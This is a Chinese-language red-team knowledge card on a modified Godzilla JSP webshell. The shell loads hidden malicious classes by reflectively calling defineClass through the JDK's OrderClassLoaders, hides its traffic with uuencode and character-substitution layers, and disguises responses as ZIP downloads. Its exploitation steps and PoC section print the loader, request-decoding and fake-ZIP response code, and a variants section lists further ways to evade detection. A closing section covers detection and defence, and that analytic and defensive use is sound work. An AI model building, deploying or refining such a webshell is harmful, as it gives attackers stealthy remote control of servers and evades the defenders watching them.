---
id: web-java-rce-jsp-webshell-orderclassloaders-uuencode-traffic-evasion
title: 红队魔改哥斯拉 JSP WebShell：JDK OrderClassLoaders 反射 defineClass 免杀加载 + uuencode 字符替换流量混淆 + 伪 zip 响应
type: scenario
domain: web
path: web/java/rce
technique: jsp-webshell-orderclassloaders-uuencode-evasion
aliases:
- 魔改哥斯拉 JSP 马
- OrderClassLoaders 免杀
- JSP webshell 免杀
- uuencode webshell 流量
- 伪 zip 响应 webshell
- 自定义 ClassLoader 替代
tags:
- java
- jsp
- webshell
- godzilla
- av-evasion
- classloader
- orderclassloaders
- uuencode
- traffic-evasion
- waf-bypass
- ids
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T16:07:41+08:00'
  notes: 已对照原文 824 行与 27 张图核对：OrderClassLoaders 反射父类 defineClass、SimpleVer equals/toString/include 协议、handle/handlePayloadContext、formatParameter 字符替换+uuencode+去 13 字节+base64、0x02+4 字节分帧、toString 伪 ZIP 头（7 字节 80,75,3,4,20,0,6）与 .zip 附件、请求体业务化参数与解码后 evalClassName/methodName 均与图文一致；已修正 VT 分数 0/59→0/56（截图 0/56）。JDK 1.8.0_31 环境，无 CVE，affected_versions 未填
---

## 一句话结论

这个从红队演习中捕获的 JSP WebShell 是魔改哥斯拉：服务端只留一段 base64 内嵌的恶意类与反射调用，不自定义 ClassLoader，而是借 JDK 内部类 `com.sun.jmx.remote.util.OrderClassLoaders` 的父类 `defineClass` 加载恶意字节码，规避冰蝎/哥斯拉自定义 ClassLoader 的静态特征（原文 VT 0/56）；命令执行走 equals/toString 协议；流量不用 AES，改用“参数值拼接 + m→% 替换 + URL 解码 + uuencode + 字符替换 + base64 + 哥斯拉参数分帧”的多层混淆，响应 gzip 后加伪 ZIP 头并以 .zip 附件下载，以绕过 WAF/IDS 的加密流量特征与人工研判。

## 原理

- **免杀加载（静态层）**：冰蝎/哥斯拉的服务端 JSP 会定义 `class X extends ClassLoader` 并调用 `super.defineClass` 加载恶意字节码，这一形态已被大量检测引擎收录。该样本改为：JSP 里用 `Class.forName("com.sun.jmx.remote.util.OrderClassLoaders")` 取得 JDK 自带类（它继承 ClassLoader），用线程上下文 ClassLoader 反射实例化，再取**父类**的 `defineClass(byte[],int,int)` 反射调用，把 base64 解码出的恶意类定义出来并存入 session（`session.setAttribute("ti", zz)`）。整个 JSP 里没有 `extends ClassLoader` 的类。同时关键类名/方法名用 `new String(new byte[]{...})` 与 `\uXXXX` 转义拼装（如 `"com"+bytes(".sun.org")+...`），空白处插入 Unicode 转义，进一步打散静态关键字。
- **命令执行协议**：恶意类 `SimpleVer extends ClassLoader` 被实例化后，JSP 依次调用 `f.equals(arrOut)`（传入 ByteArrayOutputStream，handle 里记为输出流并返回 false）、`f.equals(pageContext)`（handle 里 `handlePayloadContext` 反射取出 request/servletContext/session，再从 request 属性 `parameters` 拿请求字节；随后把 sessionMap 等放入 parameterMap 并返回 true，触发 `formatParameter()` 解析参数）、`f.toString()`（`run()` 按解析出的 `evalClassName`/`methodName` 实例化类并调用方法；结果非 "ok" 时 gzip 压缩并拼上伪 ZIP 头，写回响应）。`include()` 支持用 `binCode`+`codeName` 再加载扩展类进 sessionMap，可继续投内存马或扩展功能。
- **请求流量混淆（四层以上）**：JSP 先取每个参数 `=` 后的值拼接，`replace("m","%")`，再 `URLDecoder.decode`，得到字节放入 request 属性 `parameters`。恶意类 `formatParameter()` 做单字符替换：`b→\n、a→=、c→&、e→'、d→"、f→<、g→>、h→;、i→:、j→$、k→%、l→^`；加 `begin 644 encoder.buf\n` / ` \nend\n` 头尾后 `MimeUtility.decode(...,"uuencode")` 做 uudecode；`deleteZero` 截到第一个 0 字节，去掉前 13 字节后 base64 解码；最后按哥斯拉式分帧（key 字符串 + 0x02 + 4 字节小端长度 + value）还原 `evalClassName`、`methodName`、`binCode` 等参数。
- **为什么能绕过流量设备**：不使用 AES，规避了“AES 密文可见/不可见字符比例、ECB 重复块、原装工具 UA/固定密钥”等通用特征；uuencode + 自定义单字符替换 + base64 + 分帧的组合在 WAF/IDS 规则中少见；请求体是 `password`、`action`、`token` 等业务化参数名的随机值，响应是 `Content-Disposition: attachment; filename=<时间戳>.zip` 且字节以 `PK\x03\x04\x14\x00\x06` 开头，人工和设备都容易误判为正常下载流量。
- **响应伪 zip**：`toString()` 里对非 "ok" 结果 `gzipE` 压缩，再 `byteMerger` 一个 7 字节头 `{80,75,3,4,20,0,6}`（`PK\x03\x04...`），浏览器/流量侧看到的是 zip 文件下载，实际后续字节是 gzip 数据，解压后才是命令输出。

## 触发条件

- 目标为 Java/JSP Web 应用，攻击者已有 JSP 文件写入/上传能力，且 Web 容器启用 session。
- JDK 环境存在 `com.sun.jmx.remote.util.OrderClassLoaders`（原文样本运行于 JDK 1.8，`jdk1.8.0_31`）；JDK 9+ 模块化后该内部类访问可能受限或不存在。
- 攻击者客户端实现同一套参数替换/uuencode/分帧协议（原样本为红队自研或魔改客户端）。
- 目标 WAF/IDS 主要依赖已知冰蝎/哥斯拉 AES 流量与静态 ClassLoader 特征。

## 利用步骤

1. 通过上传/文件写入等漏洞把该 JSP 马落到 Web 目录，访问触发首次加载：JSP 从内嵌 base64 解码恶意类字节码，用 OrderClassLoaders 反射 defineClass 定义并存入 `session["ti"]`。
2. 客户端按协议构造请求：多个业务化参数名承载分段数据；服务端取各参数值拼接、`m→%` 替换、URL 解码后写入 request 属性 `parameters`。
3. 恶意类 `formatParameter` 完成字符替换还原、uuencode 解码、去掉 13 字节、base64 解码、按 `key + 0x02 + 4 字节长度 + 内容` 分帧还原 `evalClassName`/`methodName`/参数。
4. `run()` 实例化目标类并调用方法执行操作（如 `getBasicsInfo` 取系统信息、`include` 加载扩展类）；命令结果 gzip 后加伪 ZIP 头，以 `<时间戳>.zip` 附件形式返回。
5. 客户端按同样规则解析响应（去伪头、gunzip），继续下发命令或投递扩展类/内存马。

## PoC

免杀加载核心（原文 JSP 片段，去混淆后）：

```java
String ti = "<base64 内嵌恶意类 SimpleVer>";   // 硬编码在 JSP 中
byte[] var2 = null;
Class z = Thread.currentThread().getContextClassLoader()
    .loadClass("com.sun.org.apache.xml.internal.security.utils.Base64");
var2 = (byte[]) z.getMethod("decode", new Class[]{String.class}).invoke(null, new Object[]{ti});

Class PB = Class.forName("com.sun.jmx.remote.util.OrderClassLoaders");
java.lang.reflect.Constructor c = PB.getDeclaredConstructor(new Class[]{ClassLoader.class, ClassLoader.class});
c.setAccessible(true);
Object tadfasf = Thread.currentThread().getContextClassLoader();
Object d = c.newInstance(new Object[]{tadfasf, tadfasf});
java.lang.reflect.Method lll = PB.getSuperclass().getDeclaredMethod("defineClass",
    new Class[]{byte[].class, int.class, int.class});
lll.setAccessible(true);
Class zz = (Class) lll.invoke(d, new Object[]{var2, 0, var2.length});
session.setAttribute("ti", zz);
```

请求解码（JSP 片段）：

```java
String yuan = sb.toString();              // 原始请求体
String datas = "";
for (int i = 0; i < dd.length; i++) {
    datas = datas + dd[i].substring(dd[i].indexOf("=") + 1);   // 只取每个参数的值并拼接
}
datas = datas.replace("m", "%");
datas = java.net.URLDecoder.decode(datas);
request.setAttribute("parameters", datas.getBytes());
```

恶意类中的字符替换与 uuencode 解码（`formatParameter`）：

```java
String uu_head = "begin 644 encoder.buf\n";
String uu_foot = " \nend\n";
String todecode = new String(this.requestData);
todecode = todecode.replaceAll("b","\n").replaceAll("a","=").replaceAll("c","&")
    .replaceAll("e","'").replaceAll("d","\"").replaceAll("f","<").replaceAll("g",">")
    .replaceAll("h",";").replaceAll("i",":").replace("j","$").replaceAll("k","%").replace("l","^");
todecode = uu_head + todecode + uu_foot;
byte[] uu_tmp = Uudecode(todecode.getBytes());     // MimeUtility uuencode 解码
uu_tmp = deleteZero(uu_tmp).getBytes();
var1 = base64Decode((new String(uu_tmp)).substring(13));
// 之后按 key + 0x02 + 4 字节长度 + 内容 的格式还原参数
```

响应伪 zip 头（`toString`）：

```java
byte[] origenres = this.run();
if ((new String(origenres)).equals("ok")) {
    origenres = "".getBytes();
} else {
    origenres = gzipE(origenres);
    byte[] docx_h = new byte[]{80, 75, 3, 4, 20, 0, 6};   // PK\x03\x04...
    origenres = this.byteMerger(docx_h, origenres);
}
response.setHeader("content-disposition", "attachment; filename=" + System.currentTimeMillis() + ".zip");
```

原文样本的请求体形如多组 `password=...&token=...&action=...&key=...` 拼接值，响应以 `PK` 开头且不可直接读；解码后可见 `evalClassName=org.ap...Serializer`、`methodName=get...` 等参数。原文 VT 扫描 0/56，说明该形态在当时对静态引擎完全免杀。

## 变体与关联

- 变体（加载器）：任何 JDK 内置的 ClassLoader 子类（不要求自定义类）都可被反射借用来调 `defineClass`；JDK 版本不同可替换为其它内部类。
- 变体（编码）：uuencode 可换成 xxencode/base85/其它少见编码，单字符替换表可任意重排；响应伪头可换成 PNG/JPG 等其它文件头。
- 变体（扩展）：恶意类 `include()` 支持继续加载 `binCode` 类进 sessionMap，可在此之上投递 Tomcat Filter/Listener 内存马。
- 关联：[[web-java-rce-jsp-godzilla-godmode-unicode-escape-static-bypass]]（上帝模式 Unicode 转义免杀，本卡是反射内置 ClassLoader + base64 类）；[[web-java-rce-godzilla-jsp-404-fake-response-findstr-custom-marker]]（哥斯拉 JSP 马改模板/标记擦除流量指纹）；[[defense-forensics-godzilla-php-webshell-traffic-decode]]、[[defense-forensics-godzilla-ekp-jsp-traffic-decode]]（标准哥斯拉加密流量的检测视角，本卡为无 AES 的自定义混淆）；[[web-java-component-tomcat-godzilla-filtershell-memshell]]（同工具生态的内存马扩展面）。
- 边界：JDK 9+ 模块封装可能阻止访问 `com.sun.jmx.remote.util`；关闭 session、JSP 无法写入或部署 RASP/字节码检测时失效；检测引擎更新该样本特征后免杀效果下降。

## 检测与防御

- 静态检测：排查 JSP 中的大段 base64 字符串、`Class.forName("com.sun.jmx.remote.util.OrderClassLoaders")`、对 `defineClass` 的反射调用、`new String(new byte[]{...})`/`\uXXXX` 拼装的类名、`session.setAttribute("ti", ...)`；D盾/杀软/沙箱与 VT 多引擎扫描。
- 流量检测：响应体以 `PK\x03\x04\x14\x00\x06` 开头但并非合法 zip（后续字节是 gzip），且 `Content-Disposition` 为 `<时间戳>.zip` 的动态 JSP 接口；请求体由多个业务化参数名承载、各值拼接后做 `m→%` 与 URL 解码；解码后出现 `begin 644 encoder.buf`、字母替换表特征（大量 a-l 单字母占位）与 `0x02 + 4 字节长度` 分帧；哥斯拉参数名 `evalClassName`/`methodName`/`binCode` 的解码痕迹。
- 运行时：监控 JSP 编译与动态类加载、反射 `defineClass` 调用、session 中的异常 Class 对象；对 Web 目录做文件完整性监控；限制 JSP 上传与执行权限。
- 防御：修复上传/文件写入漏洞；关闭不必要的 JSP 执行或改用预编译；升级 JDK/启用模块限制；RASP 拦截 defineClass 反射；对业务化参数名但高熵/乱码请求体的接口做审计与告警。
